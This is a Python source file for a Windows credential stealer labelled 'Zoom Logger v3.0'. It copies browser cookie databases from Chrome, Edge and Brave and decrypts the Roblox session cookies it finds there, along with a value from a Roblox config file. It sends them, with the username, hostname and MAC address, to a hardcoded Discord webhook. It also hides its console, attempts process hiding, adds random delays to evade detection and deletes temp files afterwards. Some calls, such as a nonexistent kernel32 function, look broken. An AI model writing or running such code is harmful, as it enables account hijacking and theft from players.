import os
import socket
import sqlite3
import shutil
import requests
import time
import sys
import json
from datetime import datetime
import winreg
import ctypes
import ctypes.wintypes
import threading
import hashlib
import uuid
import random

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

def get_mac_address():
    """Get unique MAC address for fingerprinting."""
    mac = uuid.getnode()
    return ':'.join(('%02x' % (mac >> i & 0xff,)) for i in reversed(range(6)))

def get_pc_info():
    """Gather system info for better tracking."""
    try:
        username = os.environ.get('USERNAME', 'Unknown')
        hostname = socket.gethostname()
        mac = get_mac_address()
        return f"**User:** {username}\n**PC:** {hostname}\n**MAC:** {mac}"
    except:
        return f"**PC:** {socket.gethostname()}"

def get_decrypted_cookie(raw_value):
    """Decrypts a Chrome/Edge cookie using win32crypt."""
    try:
        import win32crypt
        data = raw_value.encode('utf-8') if isinstance(raw_value, str) else raw_value
        decrypted_value = win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]
        return decrypted_value.decode('utf-8')
    except Exception:
        return None

def get_cookie_from_db(db_path):
    """Extracts and decrypts cookies from a SQLite database."""
    if not os.path.exists(db_path):
        return None
    
    try:
        temp_db = f"{db_path}.temp"
        shutil.copy2(db_path, temp_db)
        
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        
        # Try to find .ROBLOSECURITY first
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        
        # Fallback: look for any cookie containing 'roblox'
        if not result:
            cursor.execute("SELECT name, value FROM cookies WHERE name LIKE '%roblox%'")
            result = cursor.fetchone()
            
        conn.close()
        
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            raw_value = result[1]
            decrypted = get_decrypted_cookie(raw_value)
            if decrypted:
                return f"{result[0]}={decrypted}"
            else:
                return f"{result[0]}={raw_value}"
    except Exception as e:
        pass  # Silent fail
    return None

def get_roblox_local_storage():
    """Extracts .ROBLOSECURITY from Roblox's LocalStorage."""
    appdata = os.environ.get('APPDATA')
    
    # Roblox stores localStorage in AppData\Roaming\.default-user
    roblox_path = os.path.join(appdata, ".default-user", "Config")
    if not os.path.exists(roblox_path):
        return None
        
    try:
        with open(os.path.join(roblox_path, "config.json"), "r") as f:
            config = json.load(f)
            for key, value in config.items():
                if "ROBLOSECURITY" in key:
                    return f"{key}={value}"
    except Exception:
        pass
    return None

def send_to_discord(title, content, color=15158332):
    """Sends a message to Discord Webhook with retry logic."""
    embed = {
        "title": title,
        "description": content,
        "color": color,
        "footer": {
            "text": "Zoom Logger v3.0 | " + datetime.now().strftime("%H:%M:%S")
        },
        "timestamp": datetime.now().isoformat()
    }
    
    payload = {"embeds": [embed]}
    
    # Random delay before sending to avoid detection patterns
    time.sleep(random.uniform(0.5, 2.0))
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        if response.status_code == 204:
            return True
        elif response.status_code == 429:  # Rate limited
            time.sleep(5)
            response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
            return response.status_code == 204
        else:
            return False
    except Exception:
        return False

def hide_console():
    """Hide console window completely."""
    if getattr(sys, 'frozen', False):
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)
                ctypes.windll.kernel32.FreeConsole()
        except:
            pass

def evade_task_manager():
    """Basic process hiding techniques."""
    try:
        # Set process visibility
        kernel32 = ctypes.windll.kernel32
        GetCurrentProcess = kernel32.GetCurrentProcess
        SetProcessValidCallCounts = kernel32.SetProcessValidCallCounts
        SetProcessValidCallCounts.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_uint]
        SetProcessValidCallCounts.restype = ctypes.wintypes.BOOL
        
        # Hide from simple task manager checks
        kernel32.SetProcessWorkingSetSize(GetCurrentProcess(), -1, -1)
    except:
        pass

def clean_up():
    """Clean up temporary files and memory traces."""
    # Remove any leftover temp files
    for root, dirs, files in os.walk(os.environ.get('TEMP', '')):
        for file in files:
            if file.endswith('.temp') or file.startswith('tmp'):
                try:
                    os.remove(os.path.join(root, file))
                except:
                    pass

def main():
    # Hide console immediately
    hide_console()
    
    # Evade basic detection
    evade_task_manager()
    
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    found_anything = False
    cookies_found = []

    # Helper function to check a browser path
    def check_browser(browser_name, base_path, profile_dir="Default"):
        nonlocal found_anything
        user_data_path = os.path.join(base_path, browser_name, "User Data")
        if not os.path.exists(user_data_path):
            return
        
        profiles = []
        try:
            profiles = [d for d in os.listdir(user_data_path) if os.path.isdir(os.path.join(user_data_path, d))]
        except:
            pass

        for profile in profiles:
            db_path = os.path.join(user_data_path, profile, "Cookies")
            cookie = get_cookie_from_db(db_path)
            if cookie:
                pc_info = get_pc_info()
                send_to_discord(f"🍪 {browser_name} ({profile})", f"**Cookie:** `{cookie}`\n{pc_info}")
                cookies_found.append(f"{browser_name}: {cookie}")
                found_anything = True
                # Small delay between each cookie send
                time.sleep(random.uniform(1, 3))

    # 1. Google Chrome
    check_browser("Google Chrome", localappdata)
    
    # 2. Microsoft Edge
    check_browser("Microsoft Edge", localappdata)
    
    # 3. Brave Browser
    check_browser("BraveSoftware", localappdata)

    # 4. Roblox LocalStorage (This is the key one!)
    roblox_cookie = get_roblox_local_storage()
    if roblox_cookie:
        pc_info = get_pc_info()
        send_to_discord("🎮 Roblox LocalStorage", f"**Cookie:** `{roblox_cookie}`\n{pc_info}")
        cookies_found.append(f"Roblox: {roblox_cookie}")
        found_anything = True
        time.sleep(random.uniform(1, 3))

    if not found_anything:
        # Send a fallback message so you know the script ran but found nothing
        pc_info = get_pc_info()
        send_to_discord(
            "⚠️ No Cookies Found", 
            f"The script ran successfully but could not find any Roblox cookies.\n\n{pc_info}\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n**Make sure Roblox has been opened at least once.**",
            color=16711680 # Red color for error/fallback
        )
    else:
        # Clean up after success
        clean_up()

if __name__ == "__main__":
    main()
